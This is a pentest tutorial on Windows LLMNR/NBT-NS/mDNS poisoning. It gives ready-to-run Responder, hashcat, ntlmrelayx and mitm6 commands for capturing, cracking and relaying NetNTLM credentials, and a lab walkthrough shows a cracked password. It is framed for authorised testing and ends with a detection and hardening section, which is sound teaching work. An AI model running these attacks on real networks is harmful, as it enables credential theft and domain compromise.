# LLMNR / NBT-NS / mDNS Poisoning

When Windows can't resolve a name via DNS, it falls back to broadcast/multicast
protocols — LLMNR, NBT-NS and mDNS — that trust any answer. Answer them and the
victim authenticates *to you*, handing over a NetNTLM hash to crack or relay. One
of the highest-value attacks on a Windows LAN.

**For learning and authorised testing only — systems you own or have written permission to test.**

Contents: how it works · lab setup · capture with Responder · crack · relay ·
mitm6/IPv6 · walkthrough · detection & defense · advanced.

---

## How it works

```text
Windows name resolution order:
  1. hosts file / local cache
  2. DNS
  3. LLMNR  (UDP 5355, multicast)     <- fallback
  4. NBT-NS (UDP 137,  broadcast)     <- fallback
  5. mDNS   (UDP 5353, multicast)     <- fallback

If DNS fails (typo'd share \\fileserver01, a stale drive map, WPAD lookup),
the victim BROADCASTS "who is fileserver01?". You answer "me". The victim then
tries to AUTHENTICATE to you over SMB/HTTP and sends a NetNTLMv2 response
(a challenge/response derived from the user's password hash).
```

You don't need to be on-path — you just need to be on the same segment to hear the
broadcast and reply first.

## Lab setup

```text
Attacker (Kali)       eth0  192.168.56.10
Victim workstation    192.168.56.20   (domain user LAB\jsmith)
Domain controller     192.168.56.5    dc01.lab.local   domain lab.local
```

## Capture with Responder

```bash
sudo responder -I eth0 -A            # ANALYZE only — passive, see what's resolvable (do this first)
sudo responder -I eth0 -w -d         # active: poison LLMNR/NBT-NS/mDNS + WPAD, answer DHCP
# hashes -> console + /usr/share/responder/logs/
```

Key `/etc/responder/Responder.conf` switches: `SMB`, `HTTP` (`On` to capture,
`Off` when relaying so ntlmrelayx can bind those ports), `Challenge` (set static
for v1 cracking).

## Crack the hash

```bash
hashcat -m 5600 ntlmv2.txt /usr/share/wordlists/rockyou.txt       # NetNTLMv2
hashcat -m 5500 ntlmv1.txt rockyou.txt                            # NetNTLMv1 (if you forced v1)
```

NetNTLMv2 only cracks if the password is guessable — a strong password won't fall.
That's when you **relay** instead.

## Relay instead of crack (no password needed)

```bash
# turn OFF Responder's SMB+HTTP first (Responder.conf: SMB = Off, HTTP = Off)
sudo responder -I eth0                                   # still poisons; won't answer SMB/HTTP
impacket-ntlmrelayx -tf targets.txt -smb2support         # relay to hosts WITHOUT SMB signing
impacket-ntlmrelayx -t smb://192.168.56.30 -smb2support -c 'whoami'   # exec on target
impacket-ntlmrelayx -t ldap://dc01.lab.local --escalate-user jsmith  # relay to LDAP -> AD
impacket-ntlmrelayx -tf targets.txt -socks                # park sessions in a SOCKS proxy
```

Relaying works where the target doesn't enforce **SMB signing** (workstations/
member servers often don't; DCs require it). Relaying to LDAP/LDAPS enables AD
escalation (RBCD, shadow credentials).

> What to *do* with relayed/captured auth (RBCD, delegation, coercion) is the
> **Active Directory** file. Hash modes/rules are in **Hashing / Password Cracking**.

## IPv6 takeover (mitm6)

```bash
sudo mitm6 -d lab.local                                   # become victims' IPv6 DNS via DHCPv6
sudo impacket-ntlmrelayx -6 -t ldaps://dc01.lab.local -wh fakewpad.lab.local --delegate-access
```

Dual-stack Windows prefers IPv6 and most networks don't manage it — this is often
the most reliable path.

---

## Walkthrough — capture and crack in a lab

**1. Passive look first:**

```bash
$ sudo responder -I eth0 -A
[Analyze mode] LLMNR/NBT-NS queries seen from 192.168.56.20 for 'FILESERVR'
```

**2. Go active and wait for the trigger** (user mistypes a share, or a logon script runs):

```bash
$ sudo responder -I eth0 -wd
[+] Listening for events...
[LLMNR]  Poisoned answer sent to 192.168.56.20 for name FILESERVR
[SMB] NTLMv2-SSP Client   : 192.168.56.20
[SMB] NTLMv2-SSP Username : LAB\jsmith
[SMB] NTLMv2-SSP Hash     : jsmith::LAB:1122334455667788:A1B2...:0101000000...
```

**3. Crack it:**

```bash
$ hashcat -m 5600 jsmith.hash rockyou.txt --quiet
JSMITH::LAB:1122...:A1B2...:Spring2026!
                                 ^ cracked password
```

**4. If it won't crack, relay it** (step above) to a signing-free host or to LDAP.

---

## Detection & defense (blue team)

```text
Disable LLMNR      GPO: Turn Off Multicast Name Resolution (reg EnableMulticast = 0)
Disable NBT-NS     DHCP option 001, or per-NIC "Disable NetBIOS over TCP/IP" (script at scale)
Disable mDNS       block UDP 5353 where unused
SMB signing        require it -> kills SMB relay
Channel binding/EPA on LDAP/HTTP -> kills those relays
Admin hygiene      privileged accounts don't browse random shares; LAPS; tiering
Detect             a planted responder is itself a signal — Inveigh/honey-name canaries; alert on it
```

Defender's view of the walkthrough: a host suddenly answering LLMNR/NBT-NS for many
names, plus inbound SMB auth to a non-server workstation.

---

# Advanced

## WPAD auto-proxy poisoning

```bash
sudo responder -I eth0 -wF            # -w WPAD server, -F force NTLM auth on wpad
```
Legacy clients ask the network for a proxy config; Responder answers and prompts
for auth. Mitigate with a real DNS `wpad` sinkhole record and WPAD disabled.

## Coercion — force the auth instead of waiting

PetitPotam / PrinterBug (SpoolSample) / DFSCoerce / Coercer make a target
authenticate to you on demand, turning opportunistic poisoning into a reliable
relay primitive. Concept here; the chain lives in **Active Directory**.

## NetNTLMv1 downgrade

A static `Challenge = 1122334455667788` in Responder.conf makes captured v1
responses crackable to the NT hash via rainbow tables (then pass-the-hash). Only
works where NTLMv1 is still allowed — a finding in itself.

> Pairs with **ARP Spoofing** (L2 position) and **Active Directory** (post-capture chain).

---

<div align="center">

**Author / Gresa Hisa**

</div>
